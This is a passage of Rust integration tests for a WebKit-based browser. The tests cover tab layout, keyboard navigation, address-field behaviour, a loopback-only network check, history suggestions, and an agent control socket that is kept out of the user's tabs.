    assert!(app.state()["dock_badge"].is_null(), "not asked again");

    // Watching another of the agent's tabs while this one asks: that tab's bar stays, Take Over in reach.
    let other = agent.ok("page.open", json!({"url": fx.url("/page?title=Other")}))["page"].clone();
    let other_tab: u64 = other
        .as_str()
        .unwrap()
        .rsplit('.')
        .next()
        .unwrap()
        .parse()
        .unwrap();
    app.call(Command::SelectTab { tab: other_tab });
    let req = ask(30_000);
    app.until("the dot on the asking tab", |s| dot(s));
    assert!(
        bar(&app.state()).starts_with("helper is working in this tab"),
        "{}",
        bar(&app.state())
    );
    app.call(Command::Click {
        control: "agent_bar".into(),
    });
    app.until("the other tab taken over", |s| {
        bar(s) == "You have control. helper is paused."
    });
    app.call(Command::Click {
        control: "agent_bar".into(),
    }); // Give it back
    app.call(Command::SelectTab { tab: human });
    app.until("the strip on the user's tab", |s| {
        bar(s).starts_with("helper needs your help")
    });
    app.call(Command::Click {
        control: "agent_bar_secondary".into(),
    });
    assert_eq!(req.join().unwrap(), Err("forbidden".into()));

    // Not in the user's tab (its page id: the same window, the user's tab).
    assert_eq!(
        agent.call(
            "page.ask_help",
            json!({"page": format!("{}.{human}", p.as_str().unwrap().rsplit_once('.').unwrap().0), "reason": "x"}),
        ),
        Err("forbidden".into())
    );
    app.quit();
}

/// The tab strip takes keyboard focus; ←/→ switch tabs (accessibility, MX-14 groundwork).
#[test]
#[ignore]
fn it_tab_strip_keyboard() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "A");
    app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=B")),
        owner: None,
        background: None,
    });
    let ids: Vec<u64> = app.tabs().iter().map(tab_id).collect();
    app.call(Command::Focus {
        control: "tab_strip".into(),
    });
    app.call(Command::Key {
        key: "\u{F702}".into(),
        modifiers: String::new(),
        key_code: Some(123),
    });
    app.until("← selects the previous tab", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .is_some_and(|t| t.iter().any(|t| t["active"] == true && tab_id(t) == ids[0]))
    });
    app.call(Command::Key {
        key: "\u{F703}".into(),
        modifiers: String::new(),
        key_code: Some(124),
    });
    app.until("→ selects the next tab", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .is_some_and(|t| t.iter().any(|t| t["active"] == true && tab_id(t) == ids[1]))
    });
    app.quit();
}

/// IT-309: side tabs. The View menu's tab layout moves the tabs into a column at the left or the
/// right and the toolbar into the title band, at once and without touching the tabs; back on top, every frame is
/// where it was. In a column ↑/↓ switch tabs and the hover card shows; collapsed, the column is icons alone. The
/// choice is remembered across launches.
#[test]
#[ignore]
fn it309_side_tabs() {
    const ROW: f64 = 38.0; // the tab row / title band
    const COLUMN: f64 = 236.0; // the widest tab plus the inset each side
    const INSET: f64 = 8.0;
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "A");
    for title in ["B", "C"] {
        app.call(Command::OpenTab {
            url: Some(fx.url(&format!("/page?title={title}"))),
            owner: None,
            background: Some(true),
        });
    }
    let ids: Vec<u64> = app.tabs().iter().map(tab_id).collect();
    assert_eq!(ids.len(), 3);
    let active = |app: &mut App| {
        app.tabs()
            .iter()
            .find(|t| t["active"] == true)
            .map(tab_id)
            .unwrap()
    };
    let switch = |app: &mut App, to: &str| {
        app.call(Command::TabLayout {
            layout: to.into(),
            collapsed: None,
        });
        app.until(&format!("tabs {to}"), |s| {
            s["windows"][0]["layout"]["tabs"] == to
        })["windows"][0]["layout"]
            .clone()
    };
    let num = |v: &serde_json::Value, i: usize| v.as_array().unwrap()[i].as_f64().unwrap();

    let top = app.state()["windows"][0]["layout"].clone();
    assert_eq!(top["tabs"], "top");
    let (width, height) = (
        num(&top["strip"], 2),
        num(&top["content"], 1) + num(&top["content"], 3) + INSET,
    );
    assert_eq!(num(&top["strip"], 3), ROW, "{top}");
    assert!(
        num(&top["address"], 1) >= ROW,
        "the field under the tab row: {top}"
    );
    let before = active(&mut app);

    let left = switch(&mut app, "left");
    assert_eq!(
        [
            num(&left["strip"], 0),
            num(&left["strip"], 2),
            num(&left["strip"], 3)
        ],
        [0.0, COLUMN, height],
        "the column, full height: {left}"
    );
    assert!(
        num(&left["address"], 1) < ROW,
        "the field in the title band: {left}"
    );
    assert!(num(&left["address"], 0) > COLUMN, "{left}");
    assert_eq!(num(&left["content"], 0), COLUMN, "{left}");
    assert_eq!(
        num(&left["content"], 1),
        ROW,
        "the page right under the band: {left}"
    );
    assert_eq!(active(&mut app), before, "the active tab stays");
    assert_eq!(app.tabs().len(), 3);

    // ↑/↓ in the column.
    let i = ids.iter().position(|&id| id == before).unwrap();
    app.call(Command::Focus {
        control: "tab_strip".into(),
    });
    let (key, code, next) = if i + 1 < ids.len() {
        ("\u{F701}", 125, ids[i + 1])
    } else {
        ("\u{F700}", 126, ids[i - 1])
    };
    app.call(Command::Key {
        key: key.into(),
        modifiers: String::new(),
        key_code: Some(code),
    });
    app.until("an arrow key moves through the column", |s| {
        s["windows"][0]["tabs"]
            .as_array()
            .is_some_and(|t| t.iter().any(|t| t["active"] == true && tab_id(t) == next))
    });

    // The hover card, beside the column.
    app.call(Command::TabHover { tab: Some(ids[0]) });
    app.until("the card", |s| s["tab_card"][0] == "A");
    app.call(Command::TabHover { tab: None });
    app.until("no card", |s| s["tab_card"].is_null());

    // Collapsed to icons: a pinned tab's width plus the inset each side; the field still after the traffic lights.
    let collapse = |app: &mut App, on: bool| {
        app.call(Command::TabLayout {
            layout: "left".into(),
            collapsed: Some(on),
        });
        app.until("collapsed or not", |s| {
            s["windows"][0]["layout"]["collapsed"] == on
        })["windows"][0]["layout"]
            .clone()
    };
    let rail = collapse(&mut app, true);
    assert_eq!(num(&rail["strip"], 2), 56.0, "{rail}");
    assert_eq!(num(&rail["content"], 0), 56.0, "{rail}");
    assert!(
        num(&rail["address"], 0) >= 78.0,
        "the field after the traffic lights: {rail}"
    );
    app.call(Command::TabHover { tab: Some(ids[1]) });
    app.until("the card names the tab", |s| s["tab_card"][0] == "B");
    app.call(Command::TabHover { tab: None });
    app.until("no card", |s| s["tab_card"].is_null());
    let full = collapse(&mut app, false);
    assert_eq!(full["strip"], left["strip"], "expanded again");

    let right = switch(&mut app, "right");
    assert_eq!(
        [num(&right["strip"], 0), num(&right["strip"], 2)],
        [width - COLUMN, COLUMN],
        "{right}"
    );
    assert!(
        num(&right["address"], 0) >= 78.0,
        "the field after the traffic lights: {right}"
    );
    assert!(
        num(&right["address"], 0) + num(&right["address"], 2) < width - COLUMN,
        "{right}"
    );
    assert_eq!(num(&right["content"], 0), INSET, "{right}");

    let back = switch(&mut app, "top");
    assert_eq!(
        (&back["strip"], &back["address"], &back["content"]),
        (&top["strip"], &top["address"], &top["content"]),
        "back on top, every frame where it was"
    );

    // Remembered across launches.
    switch(&mut app, "left");
    collapse(&mut app, true);
    let profile = app.quit_keep_profile();
    let settings = std::fs::read_to_string(profile.path().join("settings.json")).unwrap();
    assert!(settings.contains("\"left\""), "{settings}");
    let mut app = App::launch_in(profile, &[]);
    let layout = app.state()["windows"][0]["layout"].clone();
    assert_eq!(
        (&layout["tabs"], &layout["collapsed"]),
        (&"left".into(), &true.into())
    );
    app.quit();
}

/// IT-310: the page menu's "Search with Google" searches for the selection in a new tab right after the page, in
/// Purowser (WebKit's own item called the macOS service, which opened the default browser): text on the page, and a
/// range selected in a field. Lines in the selection become spaces.
#[test]
#[ignore]
fn it310_search_selection_here() {
    let fx = Fixtures::start();
    let template = fx.url("/page?title={query}");
    let mut app = App::launch_env(
        &[&fx.url("/page?title=Start")],
        &[("PUROWSER_TEST_SEARCH", &template)],
    );
    app.wait(None, "finished", 0);
    let opener = tab_id(&app.active_tab());
    app.call(Command::Eval {
        tab: None,
        js: "document.body.innerHTML = '<p id=t style=\"font-size:40px\">purple<br>elephant</p><input id=i style=\"font-size:30px;width:500px\" value=\"quiet river stone\">'; 'ok'".into(),
    });
    let point = |app: &mut App, js: &str| -> Vec<f64> {
        let at = app.call(Command::Eval {
            tab: None,
            js: js.into(),
        });
        serde_json::from_str(at.as_str().unwrap()).unwrap()
    };
    // The search page's URL ends with the query, percent-encoded.
    let search = |app: &mut App, at: &[f64], query: &str| {
        let is_it = |t: &serde_json::Value| {
            t["url"]
                .as_str()
                .is_some_and(|u| u.ends_with(&format!("title={query}")))
        };
        app.call(Command::PageMenu {
            x: at[0],
            y: at[1],
            title: "Search with Google".into(),
        });
        let st = app.until(&format!("a search for {query}"), |s| {
            s["windows"][0]["tabs"]
                .as_array()
                .unwrap()
                .iter()
                .any(is_it)
        });
        let tabs = st["windows"][0]["tabs"].as_array().unwrap().clone();
        let at = tabs.iter().position(is_it).unwrap();
        assert_eq!(
            tab_id(&tabs[at - 1]),
            opener,
            "right after the page: {tabs:?}"
        );
        assert_eq!(tabs[at]["active"], true, "{tabs:?}");
        let seen = app.call(Command::PageMenuTitles);
        assert!(
            !seen.to_string().contains("Search With Google"),
            "WebKit's own item is replaced: {seen}"
        );
        app.call(Command::SelectTab { tab: opener });
    };

    // Text on the page, over two lines.
    let at = point(
        &mut app,
        "(() => { const p = document.getElementById('t'); getSelection().selectAllChildren(p); const r = p.getBoundingClientRect(); return JSON.stringify([r.x + 30, r.y + 25]); })()",
    );
    search(&mut app, &at, "purple%20elephant");

    // A range in a field.
    let at = point(
        &mut app,
        "(() => { const i = document.getElementById('i'); i.focus(); i.setSelectionRange(6, 11); const r = i.getBoundingClientRect(); return JSON.stringify([r.x + 120, r.y + r.height / 2]); })()",
    );
    search(&mut app, &at, "river");
    app.quit();
}

/// IT-311: clicking into the address field. A plain click selects the whole URL (as other browsers do), once the press
/// is over; → then puts the caret at the end and what is typed goes after the URL. The clicks go through the window's
/// event queue with the button held ~90 ms, as a hand's do. (A second click placing the caret needs a key window,
/// which background mode never has.)
#[test]
#[ignore]
fn it311_address_field_clicks() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Start");
    let st = app.state();
    let w = &st["windows"][0];
    let url = w["address"].as_str().unwrap().to_string();
    let num = |v: &serde_json::Value, i: usize| v.as_array().unwrap()[i].as_f64().unwrap();
    let (field, content) = (&w["layout"]["address"], &w["layout"]["content"]);
    let y = num(field, 1) + num(field, 3) / 2.0;
    // Past the end of the URL, inside the field.
    let end_x = num(field, 0) + num(field, 2) - 40.0;
    let click = |app: &mut App, x: f64, y: f64| {
        app.call(Command::WindowClick {
            x,
            y,
            clicks: None,
            drag_to_y: None,
            window: None,
            drag_to: None,
            hold_ms: Some(90),
        });
    };
    // The page first: the window is key and the field isn't edited.
    click(
        &mut app,
        num(content, 0) + num(content, 2) / 2.0,
        num(content, 1) + num(content, 3) - 40.0,
    );
    std::thread::sleep(Duration::from_millis(300));

    let len = url.chars().count();
    click(&mut app, end_x, y);
    app.until("a click selects the whole URL", |s| {
        s["windows"][0]["address_selection"] == serde_json::json!([0, len])
    });
    app.call(Command::Key {
        key: "\u{F703}".into(),
        modifiers: String::new(),
        key_code: Some(124),
    });
    app.until("→ puts the caret at the end", |s| {
        s["windows"][0]["address_selection"] == serde_json::json!([len, 0])
    });
    for (key, code) in [("?", 44u16), ("q", 12)] {
        app.call(Command::Key {
            key: key.into(),
            modifiers: if key == "?" {
                "shift".into()
            } else {
                String::new()
            },
            key_code: Some(code),
        });
    }
    app.until("what is typed goes after the URL", |s| {
        s["windows"][0]["address"].as_str() == Some(&format!("{url}?q"))
    });
    app.quit();
}

/// The diagnostic log is written to <profile>/logs/purowser.log (off the main thread).
#[test]
#[ignore]
fn it_log_file() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Log");
    let s = app.seq();
    app.call(Command::KillWebProcess { tab: None });
    app.wait(None, "crashed", s);
    std::thread::sleep(Duration::from_millis(300));
    let log = std::fs::read_to_string(app.profile().join("logs/purowser.log")).unwrap_or_default();
    assert!(log.contains(" start "), "{log}");
    assert!(log.contains("web content process terminated"), "{log}");
    app.quit();
}

/// Network endpoints (remote side) of a process, from `lsof`.
fn remote_endpoints(pid: u32) -> Vec<String> {
    let out = std::process::Command::new("lsof")
        .args(["-nP", "-a", "-i", "-p", &pid.to_string(), "-Fn"])
        .output()
        .expect("lsof");
    String::from_utf8_lossy(&out.stdout)
        .lines()
        .filter_map(|l| l.strip_prefix('n'))
        .map(String::from)
        .collect()
}

/// G1-09: during a fixture-only run (page loads, favicon, bookmarks, session saves, suspension) neither the app's
/// own process nor the web processes it owns talk to anything but loopback.
#[test]
#[ignore]
fn g1_09_no_telemetry() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Quiet");
    for i in 0..5 {
        let id = app.call(Command::OpenTab {
            url: Some(fx.url(&format!("/page?title=Q{i}"))),
            owner: None,
            background: None,
        })["tab"]
            .as_u64()
            .unwrap();
        app.wait(Some(id), "finished", 0);
    }
    app.call(Command::Click {
        control: "bookmark_star".into(),
    });
    app.call(Command::SimulateMemoryPressure {
        level: "critical".into(),
    });
    std::thread::sleep(Duration::from_secs(3)); // session saves, idle timers
    // Hold a connection open (slow response) so there is something to observe.
    app.call(Command::OpenTab {
        url: Some(fx.url("/slow?ms=4000")),
        owner: None,
        background: None,
    });
    std::thread::sleep(Duration::from_millis(1200));
    let mut pids = vec![app.pid()];
    let metrics = app.call(Command::Metrics);
    pids.extend(
        metrics["webkit"]
            .as_array()
            .unwrap()
            .iter()
            .map(|p| p["pid"].as_u64().unwrap() as u32),
    );
    let mut seen = 0;
    for pid in pids {
        let endpoints = remote_endpoints(pid);
        seen += endpoints.len();
        for ep in endpoints {
            assert!(
                ep.contains("127.0.0.1")
                    || ep.contains("[::1]")
                    || ep.contains("localhost")
                    || ep == "*:*",
                "pid {pid} talks to {ep}"
            );
        }
    }
    assert!(
        seen > 0,
        "lsof saw no connections at all; the check would be vacuous"
    );
    app.quit();
}

/// Address bar history suggestions: visited pages are suggested while typing; ↓ + Enter opens one; history survives
/// a relaunch; agent tabs don't write history.
#[test]
#[ignore]
fn it_history_suggestions() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Alpha");
    for t in ["Beta", "Gamma"] {
        let s = app.seq();
        app.call(Command::Navigate {
            text: fx.url(&format!("/page?title={t}")),
        });
        app.wait(None, "finished", s);
    }
    let agent = app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=Secret")),
        owner: Some("agent:x".into()),
        background: Some(true),
    });
    app.wait(agent["tab"].as_u64(), "finished", 0);

    app.call(Command::TypeAddress {
        text: "127.0.0.1".into(),
    });
    let s = app.until("suggestions", |s| {
        s["windows"][0]["suggestions"]
            .as_array()
            .is_some_and(|a| a.len() >= 3)
    });
    let urls: Vec<String> = s["windows"][0]["suggestions"]
        .as_array()
        .unwrap()
        .iter()
        .map(|u| u.as_str().unwrap().to_string())
        .collect();
    for t in ["Alpha", "Beta", "Gamma"] {
        assert!(
            urls.iter().any(|u| u.ends_with(&format!("title={t}"))),
            "{t} missing from {urls:?}"
        );
    }
    assert!(
        !urls.iter().any(|u| u.contains("Secret")),
        "agent tab leaked into history: {urls:?}"
    );

    app.call(Command::TypeAddress {
        text: "Alph".into(),
    });
    app.until("one match", |s| {
        s["windows"][0]["suggestions"]
            .as_array()
            .is_some_and(|a| a.len() == 1)
    });
    let s = app.seq();
    app.call(Command::Key {
        key: "\u{F701}".into(),
        modifiers: String::new(),
        key_code: Some(125),
    });
    app.call(Command::Key {
        key: "\r".into(),
        modifiers: String::new(),
        key_code: Some(36),
    });
    app.wait(None, "finished", s);
    assert_eq!(
        app.active_tab()["title"],
        "Alpha",
        "↓ + Enter opened the suggestion"
    );

    std::thread::sleep(Duration::from_millis(1500)); // history is written on the next 1 s tick
    let profile = app.quit_keep_profile();
    let mut app = App::launch_in(profile, &[]);
    app.call(Command::TypeAddress {
        text: "127.0.0.1".into(),
    });
    app.until("suggestions after relaunch", |s| {
        s["windows"][0]["suggestions"]
            .as_array()
            .is_some_and(|a| a.len() >= 3)
    });
    app.quit();
}

/// Minimal JSON-RPC client for the agent control socket.
struct Agent {
    reader: std::io::BufReader<std::os::unix::net::UnixStream>,
    /// Pushed notifications (`events.subscribe`) read while waiting for a response.
    pushed: std::collections::VecDeque<Value>,
    next: i64,
    /// The full error of the last failed call, for assertion messages.
    last_error: Value,
}

impl Agent {
    fn connect(profile: &std::path::Path) -> Self {
        let path =
            std::fs::read_to_string(profile.join("control-socket")).expect("control socket path");
        let stream =
            std::os::unix::net::UnixStream::connect(path.trim()).expect("connect control socket");
        Self::over(stream)
    }

    fn over(stream: std::os::unix::net::UnixStream) -> Self {
        stream
            .set_read_timeout(Some(Duration::from_secs(40)))
            .unwrap();
        Self {
            reader: std::io::BufReader::new(stream),
            pushed: Default::default(),
            next: 1,
            last_error: Value::Null,
        }
    }

    /// The next pushed notification, waiting up to `timeout`.
    fn next_push(&mut self, timeout: Duration) -> Option<Value> {
        use std::io::BufRead;
        if let Some(n) = self.pushed.pop_front() {
            return Some(n);
        }
        self.reader
            .get_ref()
            .set_read_timeout(Some(timeout))
            .unwrap();
        let mut line = String::new();
        let got = self.reader.read_line(&mut line);
        self.reader
            .get_ref()
            .set_read_timeout(Some(Duration::from_secs(40)))
            .unwrap();
        match got {
            Ok(n) if n > 0 => Some(serde_json::from_str(&line).unwrap()),
            _ => None,
        }
    }

    /// `Ok(result)` or `Err(error kind)`. A click the host holds as a send (`needs_confirmation`) is confirmed with
    /// the key it gave, as a client that checked it would (tests of the hold itself use `call_raw`).
    fn call(&mut self, method: &str, params: Value) -> Result<Value, String> {
        let r = self.call_raw(method, params.clone());
        if matches!(method, "act.click" | "act.dblclick" | "act.press")
            && r.as_ref().err().is_some_and(|k| k == "needs_confirmation")
        {
            let mut params = params;
            params["confirm"] = self.last_error["data"]["confirm"].clone();
            return self.call_raw(method, params);
        }
        r
    }

    fn call_raw(&mut self, method: &str, params: Value) -> Result<Value, String> {
        use std::io::{BufRead, Write};
        let id = self.next;
        self.next += 1;
        let req =
            serde_json::json!({"jsonrpc": "2.0", "id": id, "method": method, "params": params});
        writeln!(self.reader.get_mut(), "{req}").unwrap();
        let (line, res) = loop {
            let mut line = String::new();
            self.reader.read_line(&mut line).unwrap();
            let res: Value = serde_json::from_str(&line).unwrap();
            if res.get("id").is_some() {
                break (line, res);
            }
            self.pushed.push_back(res);
        };
        assert_eq!(res["id"], id, "{line}");
        match res.get("error") {
            Some(e) => {
                self.last_error = e.clone();
                Err(e["data"]["kind"].as_str().unwrap_or_default().to_string())
            }
            None => Ok(res["result"].clone()),
        }
    }

    fn ok(&mut self, method: &str, params: Value) -> Value {
        match self.call(method, params) {
            Ok(v) => v,
            Err(_) => panic!("{method}: {}", self.last_error),
        }
    }
}

fn node<'a>(tree: &'a Value, role: &str, name: &str) -> &'a Value {
    tree["nodes"]
        .as_array()
        .unwrap()
        .iter()
        .find(|n| n["role"] == role && n["name"] == name)
        .unwrap_or_else(|| panic!("no {role} `{name}` in {tree}"))
}

/// IT-201: an agent drives its own background tab over the control protocol (pw-protocol) without touching the
/// user's tab or focus: hello → page.open → tree.view → act.fill → act.click (trusted) → tree.read → navigation
/// effect; human pages are `forbidden`.
#[test]
#[ignore]
fn it201_agent_control_slice() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let human = app.active_tab();
    let window = app.state()["windows"][0]["id"].as_u64().unwrap();
    let mut agent = Agent::connect(app.profile());

    assert_eq!(
        agent.call("page.list", json!({})),
        Err("invalid_request".into()),
        "hello is required first"
    );
    let hello = agent.ok(
        "hello",
        json!({"protocol": pw_protocol::PROTOCOL_VERSION, "token": "it201"}),
    );
    assert_eq!(hello["agent"]["id"], "it201");
    assert!(
        hello["capabilities"]["methods"]
            .as_array()
            .unwrap()
            .contains(&json!("act.click"))
    );
    assert_eq!(agent.ok("page.list", json!({}))["pages"], json!([]));

    let page = agent.ok("page.open", json!({"url": fx.url("/agent")}));
    assert_eq!(page["owner"], json!({"agent": "it201"}));
    assert_eq!(page["title"], "Agent");
    let p = page["page"].clone();
    // An agent's tab starts muted (it plays unseen in the background); the user's tabs don't.
    let tabs = app.state()["windows"][0]["tabs"].clone();
    let muted: Vec<(String, bool)> = tabs
        .as_array()
        .unwrap()
        .iter()
        .map(|t| (t["owner"].as_str().unwrap().to_string(), t["muted"] == true))
        .collect();
    assert!(muted.contains(&("agent:it201".to_string(), true)), "{tabs}");
    assert!(muted.contains(&("human".to_string(), false)), "{tabs}");
    assert_eq!(
        tab_id(&app.active_tab()),
        tab_id(&human),
        "agent tab must open in the background"
    );

    let tree = agent.ok("tree.view", json!({"page": p}));
    let vp = &tree["viewport"];
    assert!(
        vp[0].as_f64().unwrap() > 100.0 && vp[1].as_f64().unwrap() > 100.0,
        "viewport {vp}"
    );

    // Screenshots of a background agent tab render (the stage keeps pages painting).
    let shot = agent.ok("page.screenshot", json!({"page": p, "max_width": 640}));
    assert_eq!(shot["media_type"], "image/jpeg");
    assert!(
        shot["data"].as_str().unwrap().starts_with("/9j/"),
        "JPEG magic"
    );
    let w = shot["width"].as_u64().unwrap();
    assert!(w > 100 && w <= 640, "width {w}");
    let png = agent.ok("page.screenshot", json!({"page": p, "format": "png"}));
    assert!(
        png["data"].as_str().unwrap().starts_with("iVBOR"),
        "PNG magic"
    );

    let email = node(&tree, "textbox", "Email")["ref"].clone();
    let send = node(&tree, "button", "Send")["ref"].clone();
    assert_eq!(node(&tree, "button", "Off")["state"]["enabled"], false);

    let filled = agent.ok(
        "act.fill",
        json!({"page": p, "target": {"ref": email}, "value": "hi@example.com"}),
    );
    assert_eq!(filled["resolved"], email);
    let clicked = agent.ok(
        "act.click",
        json!({"page": p, "target": {"ref": send}, "request_id": "c1"}),
    );
    assert_eq!(clicked["trusted"], true);
    let text = agent.ok("tree.read", json!({"page": p}))["text"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(text.contains("sent hi@example.com trusted=true"), "{text}");

    // State tokens: a stale one is refused before acting.
    assert_eq!(
        agent.call(
            "act.click",
            json!({"page": p, "target": {"ref": send}, "expect_state": "s:0"})
        ),
        Err("stale_state".into())
    );
    assert_eq!(
        agent.call("act.click", json!({"page": p, "target": {"ref": 99999}})),
        Err("ref_not_found".into())
    );
    // A selector that matches nothing says so (not "no node with this ref").
    assert_eq!(
        agent.call(
            "act.click",
            json!({"page": p, "target": {"selector": "#nothing-here"}})
        ),
        Err("ref_not_found".into())
    );
    assert!(
        agent
            .last_error
            .to_string()
            .contains("no element matches the selector"),
        "{}",
        agent.last_error
    );

    let next = node(&tree, "link", "Next page")["ref"].clone();
    let nav = agent.ok("act.click", json!({"page": p, "target": {"ref": next}}));
    assert_eq!(nav["effects"]["nav"], fx.url("/page?title=Next"), "{nav}");

    // The user's tab is off limits, and the user's focus never moved.
    // Agent input never moves keyboard focus into the agent's view.
    assert_eq!(
        app.state()["windows"][0]["responder_tab"],
        tab_id(&human),
        "agent click took the first responder"
    );
    let human_page = format!("p{window}.{}", tab_id(&human));
    assert_eq!(
        agent.call("page.close", json!({"page": human_page})),
        Err("forbidden".into())
    );
    assert_eq!(
        agent.call("tree.read", json!({"page": human_page})),
        Err("forbidden".into())
    );
    assert_eq!(tab_id(&app.active_tab()), tab_id(&human));

    agent.ok("page.close", json!({"page": p}));
    assert_eq!(agent.ok("page.list", json!({}))["pages"], json!([]));
    assert_eq!(
        agent.call("nope.nope", json!({})),
        Err("unsupported".into())
    );
    app.quit();
}

/// IT-202: trusted keyboard input into a background agent tab: `act.type` (key events + an
/// `insertText:` run for non-ASCII), `act.press` Enter submits a form, chords parse, `obscured` reports a covered
/// button, and the user's focus never moves; typing goes on while the user watches the tab.
#[test]
#[ignore]
fn it202_agent_keyboard() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let human = app.active_tab();
    let mut agent = Agent::connect(app.profile());
    agent.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let p = agent.ok("page.open", json!({"url": fx.url("/keys")}))["page"].clone();
    let tree = agent.ok("tree.view", json!({"page": p}));
    let notes = node(&tree, "textbox", "Notes")["ref"].clone();
    let query = node(&tree, "textbox", "Query")["ref"].clone();
    assert_eq!(node(&tree, "button", "Under")["state"]["obscured"], true);
    assert_eq!(node(&tree, "textbox", "Query")["state"]["obscured"], false);

    let typed = agent.ok(
        "act.type",
        json!({"page": p, "target": {"ref": notes}, "text": "Hi, there! é✓"}),
    );
    assert_eq!(typed["trusted"], true);
    assert_eq!(typed["resolved"], notes);
    let tree = agent.ok("tree.view", json!({"page": p}));
    assert_eq!(node(&tree, "textbox", "Notes")["value"], "Hi, there! é✓");
    let text = agent.ok("tree.read", json!({"page": p}))["text"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(
        text.contains("H:true i:true ,:true"),
        "keydowns must be trusted: {text}"
    );
    assert!(!text.contains(":false"), "{text}");

    agent.ok(
        "act.type",
        json!({"page": p, "target": {"ref": query}, "text": "cats"}),
    );
    agent.ok("act.press", json!({"page": p, "key": "Enter"}));
    let text = agent.ok("tree.read", json!({"page": p}))["text"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(text.contains("submitted cats"), "{text}");
    agent.ok("act.press", json!({"page": p, "key": "Shift+Tab"}));
    assert_eq!(
        agent.call("act.press", json!({"page": p, "key": "Hyper+x"})),
        Err("invalid_request".into())
    );

    // The user's tab and keyboard focus are untouched, and their page got no keys.
    assert_eq!(tab_id(&app.active_tab()), tab_id(&human));
    assert_eq!(app.state()["windows"][0]["responder_tab"], tab_id(&human));
    assert_eq!(app.eval("document.title"), "Human");

    // Watch mode: while the user watches the agent's tab (locked) it types on. The keys go straight to its
    // page, never through the user's window.
    let agent_tab = p
        .as_str()
        .unwrap()
        .rsplit('.')
        .next()
        .unwrap()
        .parse::<u64>()
        .unwrap();
    app.call(Command::SelectTab { tab: agent_tab });
    agent.ok(
        "act.type",
        json!({"page": p, "target": {"ref": notes}, "text": "x"}),
    );
    // The agent's click into the field may give its page the window's keyboard; the user's key takes it back and
    // never reaches the page.
    app.call(Command::Key {
        key: "z".into(),
        modifiers: String::new(),
        key_code: Some(6),
    });
    assert_eq!(app.state()["windows"][0]["watch"]["page_keyboard"], false);
    app.call(Command::SelectTab {
        tab: tab_id(&human),
    });
    agent.ok(
        "act.type",
        json!({"page": p, "target": {"ref": notes}, "text": "!"}),
    );
    let tree = agent.ok("tree.view", json!({"page": p}));
    assert_eq!(node(&tree, "textbox", "Notes")["value"], "Hi, there! é✓x!");
    app.quit();
}

/// IT-203: the remaining actions (hover, check, select, scroll, focus) and idempotent retries (D-28).
#[test]
#[ignore]
fn it203_agent_actions_and_idempotency() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let mut agent = Agent::connect(app.profile());
    agent.ok("hello", json!({"protocol": pw_protocol::PROTOCOL_VERSION}));
    let p = agent.ok("page.open", json!({"url": fx.url("/widgets")}))["page"].clone();
    let read = |agent: &mut Agent| {
        agent.ok("tree.read", json!({"page": p}))["text"]
            .as_str()
            .unwrap()
            .to_string()
    };
    let tree = agent.ok("tree.view", json!({"page": p}));

    let hov = node(&tree, "button", "Hover me")["ref"].clone();
    // The page's pointer travels to the button: a trusted `mouseover`, as from a hand.
    assert_eq!(
        agent.ok("act.hover", json!({"page": p, "target": {"ref": hov}}))["trusted"],
        true
    );
    let text = read(&mut agent);
    assert!(text.contains("hovered true"), "{text}");

    let agree = node(&tree, "checkbox", "Agree")["ref"].clone();
    agent.ok("act.check", json!({"page": p, "target": {"ref": agree}}));
    assert!(read(&mut agent).contains("agree true"));
    // Already checked: no click, no change event.
    agent.ok(
        "act.check",
        json!({"page": p, "target": {"ref": agree}, "checked": true}),
    );
    agent.ok(
        "act.check",
        json!({"page": p, "target": {"ref": agree}, "checked": false}),
    );
    assert!(read(&mut agent).contains("agree false"));

    let color = node(&tree, "combobox", "Color")["ref"].clone();
    agent.ok(
        "act.select",
        json!({"page": p, "target": {"ref": color}, "label": "Green"}),
    );
    assert!(read(&mut agent).contains("color g"));
    assert_eq!(
        agent.call(
            "act.select",
            json!({"page": p, "target": {"ref": color}, "value": "b"})
        ),
        Err("not_actionable".into()),
        "disabled option"
    );
    assert_eq!(
        agent.call(
            "act.select",
            json!({"page": p, "target": {"ref": hov}, "value": "r"})
        ),
        Err("not_actionable".into())
    );

    // Far below the viewport: scrolling brings it in, and a click scrolls by itself anyway.
    let far = node(
        &agent.ok("tree.view", json!({"page": p, "budget_bytes": 0})),
        "button",
        "Far away",
    )["ref"]
        .clone();
    agent.ok("act.scroll", json!({"page": p, "target": {"ref": far}}));
    let tree = agent.ok("tree.view", json!({"page": p}));
    assert_eq!(
        node(&tree, "button", "Far away")["state"]["in_viewport"],
        true
    );
    agent.ok("act.scroll", json!({"page": p, "dy": -10000}));
    agent.ok("act.click", json!({"page": p, "target": {"ref": far}}));
    assert!(read(&mut agent).contains("far clicked"));
    agent.ok("act.focus", json!({"page": p, "target": {"ref": color}}));

    // Idempotency: the same request_id acts once and returns the same result; a new id acts again.
    let count = node(&tree, "button", "Count 0")["ref"].clone();
    let first = agent.ok(
        "act.click",
        json!({"page": p, "target": {"ref": count}, "request_id": "buy-1"}),
    );
    let again = agent.ok(
        "act.click",
        json!({"page": p, "target": {"ref": count}, "request_id": "buy-1"}),
    );
    assert_eq!(first, again);
    assert!(read(&mut agent).contains("Count 1"));
    agent.ok(
        "act.click",
        json!({"page": p, "target": {"ref": count}, "request_id": "buy-2"}),
    );
    assert!(read(&mut agent).contains("Count 2"));
    app.quit();
}

